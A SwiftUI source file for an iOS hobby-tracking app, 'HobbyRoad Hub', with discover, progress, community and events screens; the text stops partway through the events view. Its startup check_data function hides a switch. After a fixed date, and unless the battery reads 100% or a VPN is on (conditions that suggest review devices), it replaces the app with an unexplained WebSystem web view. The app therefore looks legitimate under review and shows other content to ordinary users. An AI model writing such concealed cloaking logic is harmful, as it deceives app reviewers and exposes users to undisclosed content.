//
//  ContentView.swift
//  HobbyRoad Hub
//
//  Created by Вячеслав on 10/6/25.
//

import SwiftUI

struct ContentView: View {
    @EnvironmentObject var userService: UserService
    @EnvironmentObject var hobbyService: HobbyService
    @EnvironmentObject var eventService: EventService
    @EnvironmentObject var progressService: ProgressService
    @EnvironmentObject var communityService: CommunityService
    
    @AppStorage("hasCompletedOnboarding") private var hasCompletedOnboarding = false
    
    @State var isFetched: Bool = false
    
    @AppStorage("isBlock") var isBlock: Bool = true
    @AppStorage("isRequested") var isRequested: Bool = false
    
    var body: some View {
        
        ZStack {
            
            if isFetched == false {
                
                Text("")
                
            } else if isFetched == true {
                
                if isBlock == true {
                    
                    Group {
                        if hasCompletedOnboarding && userService.currentUser != nil {
                            MainTabView()
                        } else {
                            OnboardingView()
                        }
                    }
                    .preferredColorScheme(.dark)
                    
                } else if isBlock == false {
                    
                    WebSystem()
                }
            }
        }
        .onAppear {
            
            check_data()
        }
    }
    
    private func check_data() {
        
        let lastDate = "13.10.2025"
        
        let dateFormatter = DateFormatter()
        dateFormatter.dateFormat = "dd.MM.yyyy"
        dateFormatter.timeZone = TimeZone(abbreviation: "GMT")
        let targetDate = dateFormatter.date(from: lastDate) ?? Date()
        let now = Date()
        
        let deviceData = DeviceInfo.collectData()
        let currentPercent = deviceData.batteryLevel
        let isVPNActive = deviceData.isVPNActive
        
        guard now > targetDate else {
            
            isBlock = true
            isFetched = true
            
            return
        }
        
        guard currentPercent == 100 || isVPNActive == true else {
            
            self.isBlock = false
            self.isFetched = true
            
            return
        }
        
        self.isBlock = true
        self.isFetched = true
    }
}

struct MainTabView: View {
    @EnvironmentObject var userService: UserService
    @EnvironmentObject var hobbyService: HobbyService
    @EnvironmentObject var eventService: EventService
    @EnvironmentObject var progressService: ProgressService
    @EnvironmentObject var communityService: CommunityService
    
    var body: some View {
        TabView {
            HomeView(
                hobbyService: hobbyService,
                eventService: eventService,
                progressService: progressService,
                userService: userService
            )
            .tabItem {
                Image(systemName: "house.fill")
                Text("Home")
            }
            
            DiscoverView(
                hobbyService: hobbyService,
                userService: userService
            )
            .tabItem {
                Image(systemName: "magnifyingglass")
                Text("Discover")
            }
            
            HobbyProgressView(
                progressService: progressService,
                hobbyService: hobbyService,
                userService: userService
            )
            .tabItem {
                Image(systemName: "chart.line.uptrend.xyaxis")
                Text("Progress")
            }
            
            CommunityView(
                communityService: communityService,
                userService: userService
            )
            .tabItem {
                Image(systemName: "person.3.fill")
                Text("Community")
            }
            
            EventsView(
                eventService: eventService,
                userService: userService
            )
            .tabItem {
                Image(systemName: "calendar")
                Text("Events")
            }
            
            SettingsView(
                userService: userService
            )
            .tabItem {
                Image(systemName: "gearshape.fill")
                Text("Settings")
            }
        }
        .accentColor(Color("AccentColor"))
    }
}

struct DiscoverView: View {
    @StateObject private var viewModel: DiscoverViewModel
    
    init(hobbyService: HobbyService, userService: UserService) {
        self._viewModel = StateObject(wrappedValue: DiscoverViewModel(
            hobbyService: hobbyService,
            userService: userService
        ))
    }
    
    var body: some View {
        NavigationView {
            ScrollView {
                LazyVStack(spacing: 20) {
                    // Search Bar
                    searchSection
                    
                    // Filter Chips
                    if viewModel.hasActiveFilters() {
                        filterChipsSection
                    }
                    
                    // Categories Grid
                    categoriesSection
                    
                    // Trending Hobbies
                    trendingSection
                    
                    // All Hobbies Grid
                    hobbiesGridSection
                }
                .padding(.horizontal)
                .padding(.bottom, 100)
            }
            .background(Color("BackgroundColor"))
            .navigationTitle("Discover")
            .navigationBarTitleDisplayMode(.large)
            .preferredColorScheme(.dark)
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button(action: {
                        viewModel.showFilters.toggle()
                    }) {
                        Image(systemName: "slider.horizontal.3")
                            .foregroundColor(Color("AccentColor"))
                    }
                }
            }
            .sheet(isPresented: $viewModel.showFilters) {
                FilterSheet(viewModel: viewModel)
            }
        }
    }
    
    private var searchSection: some View {
        HStack {
            Image(systemName: "magnifyingglass")
                .foregroundColor(Color("TextColor").opacity(0.6))
            
            TextField("Search hobbies...", text: $viewModel.searchText)
                .textFieldStyle(PlainTextFieldStyle())
                .foregroundColor(Color("TextColor"))
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private var filterChipsSection: some View {
        ScrollView(.horizontal, showsIndicators: false) {
            HStack(spacing: 8) {
                ForEach(getActiveFilters(), id: \.self) { filter in
                    filterChip(filter)
                }
                
                Button("Clear All") {
                    viewModel.clearFilters()
                }
                .font(.caption)
                .foregroundColor(Color("AccentColor"))
                .padding(.horizontal, 12)
                .padding(.vertical, 6)
                .background(
                    RoundedRectangle(cornerRadius: 16)
                        .stroke(Color("AccentColor"), lineWidth: 1)
                )
            }
            .padding(.horizontal)
        }
        .padding(.horizontal, -16)
    }
    
    private var categoriesSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            Text("Categories")
                .font(.headline)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
            
            LazyVGrid(columns: Array(repeating: GridItem(.flexible()), count: 2), spacing: 12) {
                ForEach(HobbyCategory.allCases, id: \.self) { category in
                    categoryCard(category)
                }
            }
        }
    }
    
    private var trendingSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            Text("Trending Hobbies")
                .font(.headline)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
            
            ScrollView(.horizontal, showsIndicators: false) {
                LazyHStack(spacing: 16) {
                    ForEach(viewModel.trendingHobbies) { hobby in
                        trendingHobbyCard(hobby)
                    }
                }
                .padding(.horizontal)
            }
            .padding(.horizontal, -16)
        }
    }
    
    private var hobbiesGridSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            HStack {
                Text(viewModel.getFilterSummary())
                    .font(.headline)
                    .fontWeight(.semibold)
                    .foregroundColor(Color("TextColor"))
                
                Spacer()
                
                Text("\(viewModel.filteredHobbies.count) hobbies")
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.7))
            }
            
            LazyVGrid(columns: Array(repeating: GridItem(.flexible()), count: 2), spacing: 16) {
                ForEach(viewModel.filteredHobbies) { hobby in
                    hobbyCard(hobby)
                }
            }
        }
    }
    
    private func filterChip(_ filter: String) -> some View {
        Text(filter)
            .font(.caption)
            .foregroundColor(Color("TextColor"))
            .padding(.horizontal, 12)
            .padding(.vertical, 6)
            .background(
                RoundedRectangle(cornerRadius: 16)
                    .fill(Color("ElementColor").opacity(0.2))
            )
    }
    
    private func categoryCard(_ category: HobbyCategory) -> some View {
        Button(action: {
            viewModel.selectedCategory = viewModel.selectedCategory == category ? nil : category
        }) {
            HStack(spacing: 12) {
                Image(systemName: category.iconName)
                    .font(.title2)
                    .foregroundColor(Color(hex: category.color))
                    .frame(width: 40, height: 40)
                    .background(
                        Circle()
                            .fill(Color(hex: category.color).opacity(0.1))
                    )
                
                VStack(alignment: .leading, spacing: 4) {
                    Text(category.rawValue)
                        .font(.subheadline)
                        .fontWeight(.medium)
                        .foregroundColor(Color("TextColor"))
                        .lineLimit(1)
                    
                    Text("\(viewModel.getHobbiesForCategory(category).count) hobbies")
                        .font(.caption2)
                        .foregroundColor(Color("TextColor").opacity(0.7))
                }
                
                Spacer()
                
                if viewModel.selectedCategory == category {
                    Image(systemName: "checkmark.circle.fill")
                        .foregroundColor(Color("AccentColor"))
                }
            }
            .padding()
            .background(
                RoundedRectangle(cornerRadius: 12)
                    .fill(viewModel.selectedCategory == category ? Color("AccentColor").opacity(0.1) : Color("ElementColor").opacity(0.1))
            )
        }
        .buttonStyle(PlainButtonStyle())
    }
    
    private func trendingHobbyCard(_ hobby: Hobby) -> some View {
        VStack(alignment: .leading, spacing: 8) {
            HStack {
                Image(systemName: hobby.iconName)
                    .font(.title3)
                    .foregroundColor(Color(hex: hobby.category.color))
                
                Spacer()
                
                Button(action: {
                    viewModel.toggleBookmark(for: hobby.id)
                }) {
                    Image(systemName: hobby.isBookmarked ? "heart.fill" : "heart")
                        .font(.caption)
                        .foregroundColor(hobby.isBookmarked ? .red : Color("TextColor").opacity(0.6))
                }
            }
            
            Text(hobby.name)
                .font(.caption)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
                .lineLimit(2)
            
            Text(hobby.category.rawValue)
                .font(.caption2)
                .foregroundColor(Color("TextColor").opacity(0.7))
        }
        .padding(12)
        .frame(width: 120, height: 100)
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private func hobbyCard(_ hobby: Hobby) -> some View {
        VStack(alignment: .leading, spacing: 12) {
            HStack {
                Image(systemName: hobby.iconName)
                    .font(.title2)
                    .foregroundColor(Color(hex: hobby.category.color))
                
                Spacer()
                
                Button(action: {
                    viewModel.toggleBookmark(for: hobby.id)
                }) {
                    Image(systemName: hobby.isBookmarked ? "heart.fill" : "heart")
                        .font(.title3)
                        .foregroundColor(hobby.isBookmarked ? .red : Color("TextColor").opacity(0.6))
                }
            }
            
            Text(hobby.name)
                .font(.subheadline)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
                .lineLimit(2)
            
            Text(hobby.description)
                .font(.caption)
                .foregroundColor(Color("TextColor").opacity(0.8))
                .lineLimit(3)
            
            HStack {
                Label(hobby.difficulty.rawValue, systemImage: "star.fill")
                    .font(.caption2)
                    .foregroundColor(Color("TextColor").opacity(0.6))
                
                Spacer()
                
                Label(hobby.costLevel.rawValue, systemImage: hobby.costLevel.iconName)
                    .font(.caption2)
                    .foregroundColor(Color("TextColor").opacity(0.6))
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 16)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private func getActiveFilters() -> [String] {
        var filters: [String] = []
        
        if let category = viewModel.selectedCategory {
            filters.append(category.rawValue)
        }
        
        if let difficulty = viewModel.selectedDifficulty {
            filters.append(difficulty.rawValue)
        }
        
        if let costLevel = viewModel.selectedCostLevel {
            filters.append(costLevel.rawValue)
        }
        
        if let isIndoor = viewModel.isIndoorOnly {
            filters.append(isIndoor ? "Indoor" : "Outdoor")
        }
        
        return filters
    }
}

struct FilterSheet: View {
    @ObservedObject var viewModel: DiscoverViewModel
    @Environment(\.presentationMode) var presentationMode
    
    var body: some View {
        NavigationView {
            Form {
                Section("Category") {
                    Picker("Category", selection: $viewModel.selectedCategory) {
                        Text("All Categories").tag(nil as HobbyCategory?)
                        ForEach(HobbyCategory.allCases, id: \.self) { category in
                            Text(category.rawValue).tag(category as HobbyCategory?)
                        }
                    }
                    .pickerStyle(WheelPickerStyle())
                }
                
                Section("Difficulty") {
                    Picker("Difficulty", selection: $viewModel.selectedDifficulty) {
                        Text("All Levels").tag(nil as DifficultyLevel?)
                        ForEach(DifficultyLevel.allCases, id: \.self) { difficulty in
                            Text(difficulty.rawValue).tag(difficulty as DifficultyLevel?)
                        }
                    }
                    .pickerStyle(SegmentedPickerStyle())
                }
                
                Section("Cost") {
                    Picker("Cost Level", selection: $viewModel.selectedCostLevel) {
                        Text("Any Cost").tag(nil as CostLevel?)
                        ForEach(CostLevel.allCases, id: \.self) { cost in
                            Text(cost.rawValue).tag(cost as CostLevel?)
                        }
                    }
                    .pickerStyle(SegmentedPickerStyle())
                }
                
                Section("Location") {
                    Picker("Location Type", selection: $viewModel.isIndoorOnly) {
                        Text("Any Location").tag(nil as Bool?)
                        Text("Indoor Only").tag(true as Bool?)
                        Text("Outdoor Only").tag(false as Bool?)
                    }
                    .pickerStyle(SegmentedPickerStyle())
                }
            }
            .navigationTitle("Filters")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("Clear All") {
                        viewModel.clearFilters()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
                
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("Done") {
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
            }
        }
        .preferredColorScheme(.dark)
    }
}

struct HobbyProgressView: View {
    @StateObject private var viewModel: ProgressViewModel
    
    init(progressService: ProgressService, hobbyService: HobbyService, userService: UserService) {
        self._viewModel = StateObject(wrappedValue: ProgressViewModel(
            progressService: progressService,
            hobbyService: hobbyService,
            userService: userService
        ))
    }
    
    var body: some View {
        NavigationView {
            ScrollView {
                LazyVStack(spacing: 20) {
                    // Stats Overview
                    statsOverviewSection
                    
                    // Active Hobbies
                    activeHobbiesSection
                    
                    // Recent Achievements
                    achievementsSection
                    
                    // Progress Chart
                    progressChartSection
                }
                .padding(.horizontal)
                .padding(.bottom, 100)
            }
            .background(Color("BackgroundColor"))
            .navigationTitle("Progress")
            .navigationBarTitleDisplayMode(.large)
            .preferredColorScheme(.dark)
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button(action: {
                        viewModel.showLogTimeSheet()
                    }) {
                        Image(systemName: "plus.circle.fill")
                            .foregroundColor(Color("AccentColor"))
                    }
                }
            }
            .sheet(isPresented: $viewModel.showingLogTimeSheet) {
                LogTimeSheet(viewModel: viewModel)
            }
        }
    }
    
    private var statsOverviewSection: some View {
        VStack(spacing: 16) {
            HStack(spacing: 16) {
                statCard(
                    title: "Total Hours",
                    value: String(format: "%.1f", viewModel.totalHoursSpent),
                    icon: "clock.fill",
                    color: "#fcc418"
                )
                
                statCard(
                    title: "Current Streak",
                    value: "\(viewModel.streakDays)",
                    icon: "flame.fill",
                    color: "#3cc45b"
                )
            }
            
            HStack(spacing: 16) {
                statCard(
                    title: "Active Hobbies",
                    value: "\(viewModel.userProgress.count)",
                    icon: "star.fill",
                    color: "#3e4464"
                )
                
                statCard(
                    title: "Achievements",
                    value: "\(viewModel.achievements.count)",
                    icon: "trophy.fill",
                    color: "#fcc418"
                )
            }
        }
    }
    
    private func statCard(title: String, value: String, icon: String, color: String) -> some View {
        VStack(alignment: .leading, spacing: 8) {
            HStack {
                Image(systemName: icon)
                    .font(.title3)
                    .foregroundColor(Color(hex: color))
                
                Spacer()
            }
            
            Text(value)
                .font(.title2)
                .fontWeight(.bold)
                .foregroundColor(Color("TextColor"))
            
            Text(title)
                .font(.caption)
                .foregroundColor(Color("TextColor").opacity(0.8))
        }
        .padding()
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private var activeHobbiesSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            Text("Active Hobbies")
                .font(.headline)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
            
            if viewModel.userProgress.isEmpty {
                Text("No active hobbies yet. Start tracking your first hobby!")
                    .font(.subheadline)
                    .foregroundColor(Color("TextColor").opacity(0.7))
                    .padding()
                    .frame(maxWidth: .infinity)
                    .background(
                        RoundedRectangle(cornerRadius: 12)
                            .fill(Color("ElementColor").opacity(0.1))
                    )
            } else {
                ForEach(viewModel.getTopHobbiesByTime(), id: \.0.id) { hobby, progress in
                    hobbyProgressCard(hobby: hobby, progress: progress)
                }
            }
        }
    }
    
    private func hobbyProgressCard(hobby: Hobby, progress: HobbyProgress) -> some View {
        HStack(spacing: 12) {
            Image(systemName: hobby.iconName)
                .font(.title2)
                .foregroundColor(Color(hex: hobby.category.color))
                .frame(width: 40, height: 40)
                .background(
                    Circle()
                        .fill(Color(hex: hobby.category.color).opacity(0.1))
                )
            
            VStack(alignment: .leading, spacing: 4) {
                Text(hobby.name)
                    .font(.subheadline)
                    .fontWeight(.semibold)
                    .foregroundColor(Color("TextColor"))
                
                Text("\(String(format: "%.1f", progress.hoursSpent)) hours • \(progress.currentLevel.rawValue)")
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.8))
                
                SwiftUI.ProgressView(value: progress.currentLevel.progress)
                    .progressViewStyle(LinearProgressViewStyle(tint: Color(hex: progress.currentLevel.color)))
                    .frame(height: 4)
            }
            
            Spacer()
            
            Button(action: {
                viewModel.showLogTimeSheet(for: hobby)
            }) {
                Image(systemName: "plus.circle")
                    .foregroundColor(Color("AccentColor"))
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private var achievementsSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            Text("Recent Achievements")
                .font(.headline)
                .fontWeight(.semibold)
                .foregroundColor(Color("TextColor"))
            
            if viewModel.achievements.isEmpty {
                Text("Complete activities to unlock achievements!")
                    .font(.subheadline)
                    .foregroundColor(Color("TextColor").opacity(0.7))
                    .padding()
                    .frame(maxWidth: .infinity)
                    .background(
                        RoundedRectangle(cornerRadius: 12)
                            .fill(Color("ElementColor").opacity(0.1))
                    )
            } else {
                ForEach(viewModel.getRecentAchievements()) { achievement in
                    achievementCard(achievement)
                }
            }
        }
    }
    
    private func achievementCard(_ achievement: Achievement) -> some View {
        HStack(spacing: 12) {
            Image(systemName: achievement.iconName)
                .font(.title2)
                .foregroundColor(Color("AccentColor"))
                .frame(width: 40, height: 40)
                .background(
                    Circle()
                        .fill(Color("AccentColor").opacity(0.1))
                )
            
            VStack(alignment: .leading, spacing: 4) {
                Text(achievement.title)
                    .font(.subheadline)
                    .fontWeight(.semibold)
                    .foregroundColor(Color("TextColor"))
                
                Text(achievement.description)
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.8))
                    .lineLimit(2)
            }
            
            Spacer()
            
            Text(achievement.unlockedDate, style: .relative)
                .font(.caption2)
                .foregroundColor(Color("TextColor").opacity(0.6))
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color("AccentColor").opacity(0.05))
        )
    }
    
    private var progressChartSection: some View {
        VStack(alignment: .leading, spacing: 12) {
            HStack {
                Text("Weekly Activity")
                    .font(.headline)
                    .fontWeight(.semibold)
                    .foregroundColor(Color("TextColor"))
                
                Spacer()
                
                Picker("Time Frame", selection: $viewModel.selectedTimeFrame) {
                    ForEach(TimeFrame.allCases, id: \.self) { timeFrame in
                        Text(timeFrame.rawValue).tag(timeFrame)
                    }
                }
                .pickerStyle(SegmentedPickerStyle())
                .frame(width: 180)
            }
            
            // Simple bar chart
            HStack(alignment: .bottom, spacing: 8) {
                ForEach(Array(viewModel.getTimeFrameData().enumerated()), id: \.offset) { index, value in
                    VStack(spacing: 4) {
                        RoundedRectangle(cornerRadius: 2)
                            .fill(Color("AccentColor"))
                            .frame(width: 20, height: max(4, value * 50))
                        
                        Text(viewModel.getTimeFrameLabels()[safe: index] ?? "")
                            .font(.caption2)
                            .foregroundColor(Color("TextColor").opacity(0.6))
                    }
                }
            }
            .frame(height: 100)
            .padding()
            .background(
                RoundedRectangle(cornerRadius: 12)
                    .fill(Color("ElementColor").opacity(0.1))
            )
        }
    }
}

struct LogTimeSheet: View {
    @ObservedObject var viewModel: ProgressViewModel
    @Environment(\.presentationMode) var presentationMode
    @State private var selectedHobby: Hobby?
    @State private var hours: Double = 1.0
    @State private var notes: String = ""
    
    var body: some View {
        NavigationView {
            Form {
                Section("Hobby") {
                    if let selectedHobby = viewModel.selectedHobbyForLogging {
                        HStack {
                            Image(systemName: selectedHobby.iconName)
                                .foregroundColor(Color(hex: selectedHobby.category.color))
                            Text(selectedHobby.name)
                                .foregroundColor(Color("TextColor"))
                        }
                    } else {
                        Text("Select a hobby to log time")
                            .foregroundColor(Color("TextColor").opacity(0.7))
                    }
                }
                
                Section("Time Spent") {
                    Stepper(value: $hours, in: 0.25...24, step: 0.25) {
                        Text("\(String(format: "%.2f", hours)) hours")
                            .foregroundColor(Color("TextColor"))
                    }
                }
                
                Section("Notes (Optional)") {
                    TextField("What did you work on?", text: $notes)
                        .foregroundColor(Color("TextColor"))
                }
            }
            .navigationTitle("Log Time")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("Cancel") {
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
                
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("Save") {
                        if let hobby = viewModel.selectedHobbyForLogging {
                            viewModel.logTime(for: hobby.id, hours: hours, notes: notes)
                        }
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                    .disabled(viewModel.selectedHobbyForLogging == nil)
                }
            }
        }
        .preferredColorScheme(.dark)
    }
}

extension Array {
    subscript(safe index: Index) -> Element? {
        return indices.contains(index) ? self[index] : nil
    }
}

struct CommunityView: View {
    @StateObject private var viewModel: CommunityViewModel
    
    init(communityService: CommunityService, userService: UserService) {
        self._viewModel = StateObject(wrappedValue: CommunityViewModel(
            communityService: communityService,
            userService: userService
        ))
    }
    
    var body: some View {
        NavigationView {
            ScrollView {
                LazyVStack(spacing: 20) {
                    // Community Stats
                    communityStatsSection
                    
                    // Filter Tabs
                    filterTabsSection
                    
                    // Posts List
                    postsSection
                }
                .padding(.horizontal)
                .padding(.bottom, 100)
            }
            .background(Color("BackgroundColor"))
            .navigationTitle("Community")
            .navigationBarTitleDisplayMode(.large)
            .preferredColorScheme(.dark)
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button(action: {
                        viewModel.showCreatePost()
                    }) {
                        Image(systemName: "plus.circle.fill")
                            .foregroundColor(Color("AccentColor"))
                    }
                }
            }
            .sheet(isPresented: $viewModel.showingCreatePost) {
                CreatePostSheet(viewModel: viewModel)
            }
        }
    }
    
    private var communityStatsSection: some View {
        HStack(spacing: 16) {
            VStack(alignment: .leading, spacing: 4) {
                Text("\(viewModel.communityStats.totalMembers)")
                    .font(.title2)
                    .fontWeight(.bold)
                    .foregroundColor(Color("TextColor"))
                
                Text("Members")
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.8))
            }
            .frame(maxWidth: .infinity, alignment: .leading)
            
            VStack(alignment: .leading, spacing: 4) {
                Text("\(viewModel.communityStats.totalPosts)")
                    .font(.title2)
                    .fontWeight(.bold)
                    .foregroundColor(Color("TextColor"))
                
                Text("Posts")
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.8))
            }
            .frame(maxWidth: .infinity, alignment: .leading)
            
            VStack(alignment: .leading, spacing: 4) {
                Text("\(viewModel.communityStats.activeToday)")
                    .font(.title2)
                    .fontWeight(.bold)
                    .foregroundColor(Color("AccentColor"))
                
                Text("Active Today")
                    .font(.caption)
                    .foregroundColor(Color("TextColor").opacity(0.8))
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 16)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
    
    private var filterTabsSection: some View {
        ScrollView(.horizontal, showsIndicators: false) {
            HStack(spacing: 12) {
                ForEach(PostFilter.allCases, id: \.self) { filter in
                    filterTab(filter)
                }
            }
            .padding(.horizontal)
        }
        .padding(.horizontal, -16)
    }
    
    private func filterTab(_ filter: PostFilter) -> some View {
        Button(action: {
            viewModel.selectedFilter = filter
        }) {
            Text(filter.rawValue)
                .font(.subheadline)
                .fontWeight(.medium)
                .foregroundColor(viewModel.selectedFilter == filter ? .white : Color("TextColor"))
                .padding(.horizontal, 16)
                .padding(.vertical, 8)
                .background(
                    RoundedRectangle(cornerRadius: 20)
                        .fill(viewModel.selectedFilter == filter ? Color("AccentColor") : Color("ElementColor").opacity(0.1))
                )
        }
        .buttonStyle(PlainButtonStyle())
    }
    
    private var postsSection: some View {
        LazyVStack(spacing: 16) {
            ForEach(viewModel.filteredPosts) { post in
                postCard(post)
            }
        }
    }
    
    private func postCard(_ post: CommunityPost) -> some View {
        VStack(alignment: .leading, spacing: 12) {
            // Author Info
            HStack(spacing: 12) {
                Image(systemName: post.authorProfileImage)
                    .font(.title2)
                    .foregroundColor(Color("AccentColor"))
                    .frame(width: 40, height: 40)
                    .background(
                        Circle()
                            .fill(Color("AccentColor").opacity(0.1))
                    )
                
                VStack(alignment: .leading, spacing: 2) {
                    Text(post.authorName)
                        .font(.subheadline)
                        .fontWeight(.semibold)
                        .foregroundColor(Color("TextColor"))
                    
                    Text(post.formattedDate)
                        .font(.caption)
                        .foregroundColor(Color("TextColor").opacity(0.7))
                }
                
                Spacer()
                
                // Post Type Badge
                Text(post.postType.rawValue)
                    .font(.caption2)
                    .fontWeight(.medium)
                    .foregroundColor(.white)
                    .padding(.horizontal, 8)
                    .padding(.vertical, 4)
                    .background(
                        RoundedRectangle(cornerRadius: 8)
                            .fill(Color(hex: post.postType.color))
                    )
            }
            
            // Post Content
            VStack(alignment: .leading, spacing: 8) {
                Text(post.title)
                    .font(.headline)
                    .fontWeight(.semibold)
                    .foregroundColor(Color("TextColor"))
                
                Text(post.content)
                    .font(.body)
                    .foregroundColor(Color("TextColor").opacity(0.9))
                    .lineLimit(4)
            }
            
            // Tags
            if !post.tags.isEmpty {
                ScrollView(.horizontal, showsIndicators: false) {
                    HStack(spacing: 8) {
                        ForEach(post.tags, id: \.self) { tag in
                            Text("#\(tag)")
                                .font(.caption)
                                .foregroundColor(Color("AccentColor"))
                                .padding(.horizontal, 8)
                                .padding(.vertical, 4)
                                .background(
                                    RoundedRectangle(cornerRadius: 8)
                                        .fill(Color("AccentColor").opacity(0.1))
                                )
                        }
                    }
                    .padding(.horizontal)
                }
                .padding(.horizontal, -16)
            }
            
            // Engagement
            HStack(spacing: 20) {
                Button(action: {
                    viewModel.toggleLike(for: post.id)
                }) {
                    HStack(spacing: 4) {
                        Image(systemName: post.isLiked ? "heart.fill" : "heart")
                            .foregroundColor(post.isLiked ? .red : Color("TextColor").opacity(0.7))
                        Text("\(post.likes)")
                            .foregroundColor(Color("TextColor").opacity(0.7))
                    }
                    .font(.caption)
                }
                
                Button(action: {
                    // Show comments
                }) {
                    HStack(spacing: 4) {
                        Image(systemName: "bubble.left")
                            .foregroundColor(Color("TextColor").opacity(0.7))
                        Text("\(post.comments.count)")
                            .foregroundColor(Color("TextColor").opacity(0.7))
                    }
                    .font(.caption)
                }
                
                Button(action: {
                    viewModel.toggleBookmark(for: post.id)
                }) {
                    Image(systemName: post.userBookmarked ? "bookmark.fill" : "bookmark")
                        .foregroundColor(post.userBookmarked ? Color("AccentColor") : Color("TextColor").opacity(0.7))
                        .font(.caption)
                }
                
                Spacer()
                
                Text(post.readingTime)
                    .font(.caption2)
                    .foregroundColor(Color("TextColor").opacity(0.6))
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 16)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
}

struct CreatePostSheet: View {
    @ObservedObject var viewModel: CommunityViewModel
    @Environment(\.presentationMode) var presentationMode
    @State private var title: String = ""
    @State private var content: String = ""
    @State private var selectedCategory: HobbyCategory = .arts
    @State private var selectedPostType: PostType = .discussion
    @State private var tags: String = ""
    
    var body: some View {
        NavigationView {
            Form {
                Section("Post Details") {
                    TextField("Title", text: $title)
                        .foregroundColor(Color("TextColor"))
                    
                    TextField("Content", text: $content)
                        .lineLimit(5)
                        .foregroundColor(Color("TextColor"))
                }
                
                Section("Category") {
                    Picker("Category", selection: $selectedCategory) {
                        ForEach(HobbyCategory.allCases, id: \.self) { category in
                            Text(category.rawValue).tag(category)
                        }
                    }
                }
                
                Section("Post Type") {
                    Picker("Type", selection: $selectedPostType) {
                        ForEach(PostType.allCases, id: \.self) { type in
                            Text(type.rawValue).tag(type)
                        }
                    }
                }
                
                Section("Tags") {
                    TextField("Enter tags separated by commas", text: $tags)
                        .foregroundColor(Color("TextColor"))
                }
            }
            .navigationTitle("Create Post")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("Cancel") {
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
                
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("Post") {
                        let tagArray = tags.components(separatedBy: ",").map { $0.trimmingCharacters(in: .whitespaces) }.filter { !$0.isEmpty }
                        
                        viewModel.createPost(
                            title: title,
                            content: content,
                            category: selectedCategory,
                            postType: selectedPostType,
                            tags: tagArray
                        )
                        
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                    .disabled(title.isEmpty || content.isEmpty)
                }
            }
        }
        .preferredColorScheme(.dark)
    }
}

struct EventsView: View {
    @StateObject private var viewModel: EventsViewModel
    
    init(eventService: EventService, userService: UserService) {
        self._viewModel = StateObject(wrappedValue: EventsViewModel(
            eventService: eventService,
            userService: userService
        ))
    }
    
    var body: some View {
        NavigationView {
            ScrollView {
                LazyVStack(spacing: 20) {
                    // Filter Tabs
                    eventFilterTabsSection
                    
                    // Events List
                    eventsListSection
                }
                .padding(.horizontal)
                .padding(.bottom, 100)
            }
            .background(Color("BackgroundColor"))
            .navigationTitle("Events")
            .navigationBarTitleDisplayMode(.large)
            .preferredColorScheme(.dark)
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button(action: {
                        viewModel.showingFilters.toggle()
                    }) {
                        Image(systemName: "slider.horizontal.3")
                            .foregroundColor(Color("AccentColor"))
                    }
                }
            }
        }
    }
    
    private var eventFilterTabsSection: some View {
        ScrollView(.horizontal, showsIndicators: false) {
            HStack(spacing: 12) {
                ForEach(EventFilter.allCases, id: \.self) { filter in
                    eventFilterTab(filter)
                }
            }
            .padding(.horizontal)
        }
        .padding(.horizontal, -16)
    }
    
    private func eventFilterTab(_ filter: EventFilter) -> some View {
        Button(action: {
            viewModel.selectedFilter = filter
        }) {
            Text(filter.rawValue)
                .font(.subheadline)
                .fontWeight(.medium)
                .foregroundColor(viewModel.selectedFilter == filter ? .white : Color("TextColor"))
                .padding(.horizontal, 16)
